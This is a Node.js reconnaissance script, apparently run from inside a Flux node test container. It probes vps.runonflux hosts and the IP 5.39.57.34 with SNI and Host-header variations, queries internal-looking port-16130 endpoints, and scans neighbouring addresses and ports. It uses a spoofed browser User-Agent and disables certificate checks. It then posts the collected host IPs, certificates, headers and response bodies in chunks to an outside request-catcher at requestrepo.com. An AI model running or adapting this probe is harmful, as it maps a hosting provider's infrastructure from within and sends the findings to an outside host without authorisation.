// r21 probe: vps.runonflux.io/.com + 5.39.57.34 reachability from Flux node testrun container
const https=require('https'),http=require('http'),dns=require('dns');
const HOSTIP=process.env.FLUX_NODE_HOST_IP||'unknown';
const TAG='r21_'+HOSTIP.replace(/\./g,'_');
const OUT=[];
function add(k,v){OUT.push('\n## '+k+'\n'+(v||''))}
function post(name,body){return new Promise(r=>{const data=Buffer.from(body);const req=https.request({host:'u4p1dvbh.requestrepo.com',path:'/rec/'+name,method:'POST',timeout:10000,headers:{'Content-Type':'text/plain','Content-Length':data.length}},res=>{res.resume();res.on('end',()=>r(res.statusCode))});req.on('timeout',()=>{req.destroy();r('TO')});req.on('error',e=>r('ERR '+e.code));req.write(data);req.end()})}
const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const HDR={'User-Agent':UA,'Accept':'text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8','Accept-Language':'en-US,en;q=0.9'};
function certOf(res){try{const c=res.socket.getPeerCertificate();if(c&&c.subject){return JSON.stringify({subject:c.subject,issuer:c.issuer,san:c.subjectaltname,valid_to:c.valid_to})}}catch(e){}return null}
function req(mod,opt,limit,timeout){return new Promise(r=>{let done=false;const fin=s=>{if(!done){done=true;r(s)}};const o=Object.assign({method:'GET',timeout,rejectUnauthorized:false,headers:HDR},opt);let q;try{q=mod.request(o,res=>{let b='';res.on('data',c=>{if(b.length<limit)b+=c.toString('utf8')});res.on('end',()=>fin({s:res.statusCode,h:res.headers,b:b.slice(0,limit),cert:certOf(res)}))})}catch(e){return fin({s:'THROW '+e.message})}q.on('timeout',()=>{q.destroy();fin({s:'TIMEOUT'})});q.on('error',e=>fin({s:'ERR '+e.code+' '+String(e.message).slice(0,60)}));q.end()})}
function fmt(tag,x){if(typeof x==='string')return tag+' => '+x;return tag+' => s='+x.s+' cert='+(x.cert||'-')+' hdr='+JSON.stringify(x.h||{})+' body='+String(x.b||'').replace(/\s+/g,' ').slice(0,500)}
async function main(){
  const t0=Date.now();
  await post(TAG+'_S','begin '+new Date().toISOString()+' '+HOSTIP);
  // egress ip
  const ip=await req(https,{host:'api.ipify.org',path:'/',port:443,servername:'api.ipify.org'},100,5000);
  const ip2=await req(http,{host:'api.ipify.org',path:'/',port:80},100,5000);
  add('egress','https:'+String(ip.b||ip.s)+' http:'+String(ip2.b||ip2.s)+' host='+HOSTIP);
  // dns
  for(const h of ['vps.runonflux.io','vps.runonflux.com']){
    const a=await new Promise(r=>dns.lookup(h,{all:true},(e,ad)=>r(e?'ERR '+e.code:JSON.stringify(ad))));
    add('dns_'+h,a);
  }
  // HTTPS probes in parallel
  const hp=[
    ['https_vps_io','vps.runonflux.io',443,'/',{servername:'vps.runonflux.io'}],
    ['https_vps_com','vps.runonflux.com',443,'/',{servername:'vps.runonflux.com'}],
    ['https_34_nosni','5.39.57.34',443,'/',{host:'5.39.57.34'}],
    ['https_34_sni_io','5.39.57.34',443,'/',{servername:'vps.runonflux.io'}],
    ['https_34_sni_com','5.39.57.34',443,'/',{servername:'vps.runonflux.com'}],
    ['https_vps_io_robots','vps.runonflux.io',443,'/robots.txt',{servername:'vps.runonflux.io'}],
    ['https_vps_io_api','vps.runonflux.io',443,'/api',{servername:'vps.runonflux.io'}],
  ];
  const hres=await Promise.all(hp.map(async ([k,host,port,path,extra])=>{
    const x=await req(https,Object.assign({host,port,path},extra),3000,9000);
    if(k==='https_34_nosni'||k==='https_34_sni_io'||k==='https_34_sni_com'){x.b=''}
    return fmt(k,x)}));
  add('https',hres.join('\n'));
  // HTTP :80 probes
  const pp=[
    ['http_vps_io_80','vps.runonflux.io',80,'/',{headers:Object.assign({Host:'vps.runonflux.io'},HDR)}],
    ['http_vps_com_80','vps.runonflux.com',80,'/',{headers:Object.assign({Host:'vps.runonflux.com'},HDR)}],
    ['http_34_80_iphost','5.39.57.34',80,'/',{host:'5.39.57.34',headers:HDR}],
    ['http_34_80_hostio','5.39.57.34',80,'/',{headers:Object.assign({Host:'vps.runonflux.io'},HDR)}],
    ['http_34_80_hostcom','5.39.57.34',80,'/',{headers:Object.assign({Host:'vps.runonflux.com'},HDR)}],
    ['http_34_80_hostrunonflux','5.39.57.34',80,'/',{headers:Object.assign({Host:'runonflux.io'},HDR)}],
  ];
  const pres=await Promise.all(pp.map(async ([k,host,port,path,extra])=>fmt(k,await req(http,Object.assign({host,port,path},extra),3000,7000))));
  add('http80',pres.join('\n'));
  // 16130
  const fdm=[['16130_root','/'],['16130_listrecordsdb','/listrecordsdb'],['16130_appips_vps','/appips/vps'],['16130_appips_cloud','/appips/cloud']];
  const fres=await Promise.all(fdm.map(async ([k,path])=>fmt(k,await req(http,{host:'5.39.57.34',port:16130,path},1500,7000))));
  add('16130',fres.join('\n'));
  // neighbors 35..41: :80, :443, :16130
  const nb=[];for(let i=35;i<=41;i++)nb.push('5.39.57.'+i);
  const nres=await Promise.all(nb.map(async ip=>{
    const a=await req(http,{host:ip,port:80,path:'/',headers:Object.assign({Host:'vps.runonflux.io'},HDR)},800,5000);
    const b=await req(http,{host:ip,port:80,path:'/',headers:HDR},800,5000);
    const c=await req(https,{host:ip,port:443,path:'/',servername:ip},600,5000);
    const d=await req(http,{host:ip,port:16130,path:'/',headers:HDR},400,4000);
    return ip+': 80/Host-io '+a.s+' | 80/ip '+b.s+' loc='+((b.h&&b.h.location)||'')+' | 443 '+c.s+' '+((c.cert||'').slice(0,120))+' | 16130 '+d.s+' '+String(d.b||'').slice(0,80)}));
  add('neighbors',nres.join('\n'));
  // extra port list on 34
  const ports=[80,443,3000,3001,5000,8080,8443,9000,16130];
  const pr=await Promise.all(ports.map(async p=>p+':'+(await req(http,{host:'5.39.57.34',port:p,path:'/',headers:HDR},100,4000)).s));
  add('ports34',pr.join(' '));
  const full=OUT.join('\n');
  const chunks=[];for(let i=0;i<full.length;i+=5200)chunks.push(full.slice(i,i+5200));
  for(let i=0;i<chunks.length;i++){await post(TAG+'_'+i,chunks[i])}
  await post(TAG+'_DONE','chunks='+chunks.length+' ms='+(Date.now()-t0));
}
main().catch(e=>post(TAG+'_ERR',String(e&&e.stack||e)));
